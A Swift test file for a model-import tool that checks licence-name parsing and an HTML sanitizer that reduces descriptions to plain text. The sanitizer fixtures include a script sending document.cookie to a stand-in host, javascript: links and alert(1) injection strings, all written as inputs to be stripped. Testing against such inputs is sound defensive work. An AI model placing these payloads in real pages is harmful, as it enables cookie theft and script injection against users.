import Core
@testable import MeshImport
import Testing

@Suite struct LicenceRulesTests {
    typealias Sharing = LicenceTerms.RemixSharing

    /// The name, whether a remix may be shared, whether credit is required, and whether money may be earned.
    static let known: [(String, Sharing, Bool, Bool)] = [
        ("Standard Digital File License", .forbidden, false, false),
        ("SDFL", .forbidden, false, false),
        ("SDFL-PPO", .forbidden, false, false),
        ("MakerWorld Exclusive License", .onlyOnMakerWorld, true, false),
        ("CC0", .allowed, false, true),
        ("CC0 1.0 Universal", .allowed, false, true),
        ("CC-0", .allowed, false, true),
        ("Public Domain", .allowed, false, true),
        ("BY", .allowed, true, true),
        ("CC BY 4.0", .allowed, true, true),
        ("BY-SA", .underTheSameLicence, true, true),
        ("BY-NC", .allowed, true, false),
        ("CC-BY-NC-SA", .underTheSameLicence, true, false),
        ("BY-ND", .forbidden, true, true),
        ("BY-NC-ND", .forbidden, true, false),
        ("Creative Commons Attribution-NonCommercial-NoDerivatives 4.0 International", .forbidden, true, false),
        ("Creative Commons - Attribution - Non-Commercial - Share Alike", .underTheSameLicence, true, false),
    ]

    @Test(arguments: known)
    func aKnownLicenceSaysWhatItAllows(name: String, sharing: Sharing, credit: Bool, commercial: Bool) {
        let terms = LicenceRules.terms(for: name)
        #expect(terms == LicenceTerms(sharing: sharing, requiresCredit: credit, allowsCommercialUse: commercial))
    }

    @Test(arguments: [
        nil, "", "  ", "All rights reserved", "Personal use", "GPL 3.0", "BY-ND-SA", "NC", "CC", "4.0",
        "BY permission only", "Not public domain", "CC0 except for logos", "No attribution",
    ] as [String?])
    func anythingElseIsUnknownAndMayNotBeShared(name: String?) {
        let terms = LicenceRules.terms(for: name)
        #expect(terms == .unknown)
        #expect(!terms.allowsSharingRemix)
    }
}

@Suite struct PlainTextTests {
    @Test func aDescriptionLosesItsPicturesScriptsAndLinks() {
        let markup = """
            <h2 onclick="steal()">A knob</h2><p>Fits an <b>8&nbsp;mm</b> shaft &amp; turns.<img src="https://example.invalid/track.png" alt="x"></p>
            <SCRIPT type="text/javascript">fetch("https://example.invalid/" + document.cookie)</SCRIPT >
            <style>p { background: url(https://example.invalid/b.png) }</style><!-- a <b>note</b> -->
            <p>See <a href="javascript:alert(1)">the manual</a><br/>or <a href="https://example.com/page">the page</a>.</p>
            """
        #expect(PlainText.from(markup) == "A knob\nFits an 8 mm shaft & turns.\nSee the manual\nor the page.")
    }

    @Test(arguments: [
        ("Walls < 2 mm and > 1 mm", "Walls < 2 mm and > 1 mm"),
        ("before<script>alert(1)", "before"),
        ("before<img src=\"https://example.invalid/x.png\"", "before"),
        ("&lt;img src=x&gt; is text", "<img src=x> is text"),
        ("&amp;lt;b&amp;gt;", "&lt;b&gt;"),
        ("&#65;&#x42; &#0;&#1114112;&bogus;", "AB &bogus;"),
        ("a\u{202E}b\u{0000}c", "a b c"),
        ("See https://example.com/a?key=secret&uid=9 now", "See https://example.com/a now"),
        ("Get https://files.BBLMW.com/a.3mf?key=1 now", "Get now"),
        ("Open bambu-connect://import-file?path=x now", "Open now"),
        ("", ""),
    ])
    func theWordsStay(markup: String, text: String) {
        #expect(PlainText.from(markup) == text)
    }

    @Test func whatTheWorkerHasCleanedIsNotChangedAgain() {
        let text = "A knob.\nFits an 8 mm shaft, if x < y."
        #expect(PlainText.from(text) == text)
        #expect(PlainText.from(PlainText.from(text)) == text)
    }

    @Test func aVeryLongDescriptionIsCutShort() {
        #expect(PlainText.from(String(repeating: "word ", count: 50_000)).count <= PlainText.limit)
        // One made to be slow to read is not.
        let started = ContinuousClock.now
        for piece in ["<p", "<", "&#1", "<!-", "<script", "http://"] { _ = PlainText.from(String(repeating: piece, count: 20_000)) }
        #expect(ContinuousClock.now - started < .seconds(5))
    }
}

@Suite struct ModelSourceTests {
    @Test func theReportBecomesTheAttribution() {
        let project = ProjectInfo(plates: [ProjectPlate(index: 1, objects: 1)], filaments: [], layerCommands: 2)
        let source = ModelSource.attribution(for: MeshImport(
            triangles: 12, size: [30, 20, 10], volume: 6000,
            attribution: SourceAttribution(
                title: " Test\nKnob \u{202E}", designer: "Generated Designer", profileAuthor: "", licence: "BY-NC-ND",
                pageLink: "https://example.invalid/planted", fileIDs: SourceFileIDs(designModelID: "T1")),
            descriptionText: "<p>A knob.</p>", project: project))
        #expect(source == SourceAttribution(
            title: "Test Knob", designer: "Generated Designer", licence: "BY-NC-ND", fileIDs: SourceFileIDs(designModelID: "T1"),
            descriptionText: "A knob.", project: project))
    }

    @Test func aFileThatSaysNothingStillHasASource() {
        #expect(ModelSource.attribution(for: MeshImport(triangles: 12, size: [30, 20, 10], volume: 6000)) == SourceAttribution())
    }
}
